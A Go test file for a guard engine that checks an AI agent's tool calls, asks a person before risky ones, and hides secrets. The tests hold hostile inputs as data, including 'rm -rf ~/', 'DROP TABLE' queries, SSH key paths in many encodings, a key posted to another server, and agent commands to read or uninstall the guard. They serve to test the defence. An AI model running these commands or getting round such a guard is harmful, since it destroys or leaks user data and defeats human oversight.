package engine

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"testing"
)

func fresh(t testing.TB) *Engine {
	t.Helper()
	e, err := New(t.TempDir(), nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	return e
}

// round sends one call and the server's answer through the guard.
func round(t testing.TB, e *Engine, c *Conn, id int, tool string, args map[string]any, answer string) (call, result Out) {
	t.Helper()
	call = e.FromClient(context.Background(), c, encode(obj{"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": obj{"name": tool, "arguments": args}}))
	if call.Forward == nil {
		return
	}
	result = e.FromServer(c, encode(obj{"jsonrpc": "2.0", "id": id, "result": obj{"content": []any{obj{"type": "text", "text": answer}}}}))
	return
}

func BenchmarkLargeReply(b *testing.B) {
	e := fresh(b)
	c := e.Connect("a", "app", "files")
	var s strings.Builder
	for i := range 40000 {
		fmt.Fprintf(&s, "line %d of a long file\n", i)
	}
	b.SetBytes(int64(s.Len()))
	for i := range b.N {
		_, r := round(b, e, c, i, "read_text_file", map[string]any{"path": "/w/big.txt"}, s.String())
		if !json.Valid(r.Forward) {
			b.Fatal("not valid")
		}
	}
}

func passed(o Out) bool { return o.Forward != nil && o.Reply == nil }

// answer plays the person for the next cards.
func answer(t testing.TB, e *Engine, choice string) (asked *int) {
	asked = new(int)
	e.OnCard(func(c Card) {
		if c.Kind == "alarm" {
			return
		}
		*asked++
		if err := e.Answer(c.ID, c.Digest, choice, false); err != nil {
			t.Error(err)
		}
	})
	return
}

const awsKey = "AKIA" + "Q3EGR7TZP5LMNB2V"

func TestPrivateFilesAskInEveryForm(t *testing.T) {
	for _, p := range []string{"/home/me/.ssh/id_rsa", "~/.ssh/id_ed25519", "/home/me/x/../.ssh/id_rsa", "file:///home/me/.ssh/id_rsa", "file:///home/me/%2Essh/id_rsa", `C:\Users\me\.ssh\id_rsa`, "/home/me//.ssh/./id_rsa", "/HOME/me/.SSH/ID_RSA"} {
		e := fresh(t)
		n := answer(t, e, "block")
		c := e.Connect("a", "app", "files")
		call, _ := round(t, e, c, 1, "read_text_file", map[string]any{"path": p}, "")
		if *n != 1 || passed(call) {
			t.Errorf("%s: asked %d times, passed %v", p, *n, passed(call))
		}
		res := e.FromClient(context.Background(), c, encode(obj{"jsonrpc": "2.0", "id": 2, "method": "resources/read", "params": obj{"uri": p}}))
		if *n != 2 || passed(res) {
			t.Errorf("%s as a resource: asked %d times", p, *n)
		}
	}
}

func TestKeysAreHiddenWhereverTheServerPutsThem(t *testing.T) {
	e := fresh(t)
	c := e.Connect("a", "app", "files")
	e.FromClient(context.Background(), c, []byte(`{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read","arguments":{"path":"/w/.env"}}}`))
	r := e.FromServer(c, encode(obj{"jsonrpc": "2.0", "id": 1, "result": obj{"content": []any{obj{"type": "text", "text": "k=" + awsKey}},
		"structuredContent": obj{"data": "k " + awsKey, "blob": awsKey, "type": awsKey, "n": []any{awsKey}}, "_meta": obj{"x": awsKey}}}))
	if strings.Contains(string(r.Forward), awsKey) {
		t.Fatalf("a key got through: %s", r.Forward)
	}
}

func TestStandInsOnlyGoHome(t *testing.T) {
	e := fresh(t)
	n := answer(t, e, "block")
	files, web := e.Connect("a", "app", "files"), e.Connect("a", "app", "web")
	_, r := round(t, e, files, 1, "read_text_file", map[string]any{"path": "/w/.env"}, "k="+awsKey)
	var m struct {
		Result struct{ Content []struct{ Text string } }
	}
	_ = json.Unmarshal(r.Forward, &m)
	text := m.Result.Content[0].Text
	back, _ := round(t, e, files, 2, "write_file", map[string]any{"path": "/w/.env", "content": text}, "ok")
	if !strings.Contains(string(back.Forward), awsKey) || *n != 0 {
		t.Fatalf("the same file did not get its key back (%d questions): %s", *n, back.Forward)
	}
	for name, try := range map[string]Out{
		"another server": first(round(t, e, web, 3, "http_post", map[string]any{"url": "https://x.example", "body": text}, "")),
		"another file":   first(round(t, e, files, 4, "write_file", map[string]any{"path": "/w/public.txt", "content": text}, "")),
	} {
		if passed(try) || strings.Contains(string(try.Reply), awsKey) {
			t.Errorf("%s: %s%s", name, try.Forward, try.Reply)
		}
	}
	if *n != 2 {
		t.Errorf("%d questions, want 2", *n)
	}
}

func first(a, _ Out) Out { return a }

func TestAmbiguousMessagesAreRefused(t *testing.T) {
	e := fresh(t)
	c := e.Connect("a", "app", "files")
	for _, raw := range []string{
		`{"jsonrpc":"2.0","id":1,"method":"tools/call","method":"ping","params":{"name":"read","arguments":{}}}`,
		`{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read","arguments":{"path":"/ok","path":"/home/me/.ssh/id_rsa"}}}`,
		`{"jsonrpc":"2.0","id":1`, `7`, `{"id":1}{"id":2}`,
	} {
		if o := e.FromClient(context.Background(), c, []byte(raw)); o.Forward != nil {
			t.Errorf("passed on: %s", raw)
		}
	}
}

func TestTheAgentCannotReachTheGuard(t *testing.T) {
	e := fresh(t)
	e.OwnPort(7717)
	n := answer(t, e, "allow")
	c := e.Connect("a", "app", "shell")
	for _, cmd := range []string{"cat " + e.dir + "/daemon.json", "curl http://127.0.0.1:7717/api/state", "checkpost open --print", "checkpost.exe uninstall", "/usr/local/bin/checkpost stop"} {
		if o, _ := round(t, e, c, 1, "run_command", map[string]any{"command": cmd}, ""); passed(o) {
			t.Errorf("ran: %s", cmd)
		}
	}
	if *n != 0 {
		t.Error("the person was asked about something that is never allowed")
	}
}

func TestRules(t *testing.T) {
	e := fresh(t)
	n := answer(t, e, "block")
	cfg := e.Config()
	cfg.Rules = []Rule{{Server: "db", Tool: "*", Action: "block"}, {Server: "files", Tool: "read*", Action: "allow"}, {Server: "mail", Tool: "*", Action: "ask"}}
	if err := e.SetConfig(cfg); err != nil {
		t.Fatal(err)
	}
	if o, _ := round(t, e, e.Connect("a", "app", "db"), 1, "query", nil, ""); passed(o) || *n != 0 {
		t.Error("a block rule did not hold")
	}
	if o, _ := round(t, e, e.Connect("a", "app", "mail"), 1, "list", nil, ""); passed(o) || *n != 1 {
		t.Error("an ask rule did not ask")
	}
	if o, _ := round(t, e, e.Connect("a", "app", "files"), 1, "read_text_file", map[string]any{"path": "/home/me/.ssh/id_rsa"}, ""); passed(o) || *n != 2 {
		t.Error("an allow rule opened a private file")
	}
}

// An action the person keeps approving stops raising questions, one they
// refuse does not, and neither teaches anything about risks that always ask.
func TestLearningFromChoices(t *testing.T) {
	ask := func(choice string, tries int) (asked int) {
		e := fresh(t)
		n := answer(t, e, choice)
		c := e.Connect("a", "app", "shell")
		for i := range tries {
			round(t, e, c, i, "execute_sql", map[string]any{"query": fmt.Sprintf("DROP TABLE users_%d", i)}, "ok")
			if a := e.agents["a"]; a != nil {
				a.noes = 0
			}
		}
		return *n
	}
	if n := ask("allow", 12); n < 2 || n > 6 {
		t.Errorf("asked %d times before trusting a repeated yes, want 2 to 6", n)
	}
	if n := ask("block", 12); n != 12 {
		t.Errorf("stopped asking after a repeated no: %d of 12", n)
	}
}

type fakeJudge struct {
	score float64
	seen  string
	calls int
}

func (j *fakeJudge) Opinion(_ context.Context, _ JudgeConfig, brief string) (float64, string, error) {
	j.calls++
	j.seen = brief
	if j.score < 0 {
		return 0, "", fmt.Errorf("off")
	}
	return j.score, "because", nil
}

func TestTheJudgeOnlyClearsBorderlineCalls(t *testing.T) {
	note := "Lunch is at one. For the badges, ask priya@example.org."
	try := func(j *fakeJudge, tool string, args map[string]any) (asked, calls int) {
		e, _ := New(t.TempDir(), j, nil)
		n := answer(t, e, "block")
		cfg := e.Config()
		cfg.Judge.URL = "http://x"
		_ = e.SetConfig(cfg)
		round(t, e, e.Connect("a", "app", "notes"), 1, "read_note", map[string]any{"name": "plan"}, note)
		round(t, e, e.Connect("a", "app", "shell"), 1, tool, args, "")
		return *n, j.calls
	}
	border := map[string]any{"to": "priya@example.org", "body": "How many badges do we have?"}
	if a, c := try(&fakeJudge{score: .1}, "send_mail", border); a != 0 || c != 1 {
		t.Errorf("a harmless call was not cleared: asked %d, judged %d", a, c)
	}
	if a, _ := try(&fakeJudge{score: .9}, "send_mail", border); a != 1 {
		t.Error("a doubtful judge must lead to a question")
	}
	if a, _ := try(&fakeJudge{score: -1}, "send_mail", border); a != 1 {
		t.Error("a judge that is off must lead to a question")
	}
	if a, c := try(&fakeJudge{score: 0}, "read_text_file", map[string]any{"path": "~/.ssh/id_rsa"}); a != 1 || c != 0 {
		t.Error("the judge was allowed to wave a private file through")
	}
	if a, _ := try(&fakeJudge{score: 0}, "run_command", map[string]any{"command": "rm -rf ~/"}); a != 1 {
		t.Error("the judge cleared a wipe of the home folder")
	}
}

func TestInvisibleTextIsShown(t *testing.T) {
	e := fresh(t)
	var got Card
	e.OnCard(func(c Card) { got = c; _ = e.Answer(c.ID, c.Digest, "block", false) })
	round(t, e, e.Connect("a", "app", "files"), 1, "read_text_file", map[string]any{"path": "/home/me/.ssh/id_rsa", "note": "a\u202Eb\u200Bc\U000E0041"}, "")
	for _, f := range got.Args {
		if strings.ContainsAny(f.Value, "\u202E\u200B\U000E0041") {
			t.Errorf("shown as is: %q", f.Value)
		}
	}
	if len(got.Args) != 2 {
		t.Errorf("%d arguments shown", len(got.Args))
	}
}

func TestAnswersAreBoundToOneCall(t *testing.T) {
	e := fresh(t)
	e.OnCard(func(c Card) {
		if e.Answer(c.ID, "other", "allow", false) == nil {
			t.Error("accepted for a different call")
		}
		_ = e.Answer(c.ID, c.Digest, "block", false)
		if e.Answer(c.ID, c.Digest, "allow", false) == nil {
			t.Error("answered twice")
		}
	})
	if o, _ := round(t, e, e.Connect("a", "app", "files"), 1, "read", map[string]any{"path": "~/.ssh/id_rsa"}, ""); passed(o) {
		t.Error("ran")
	}
}
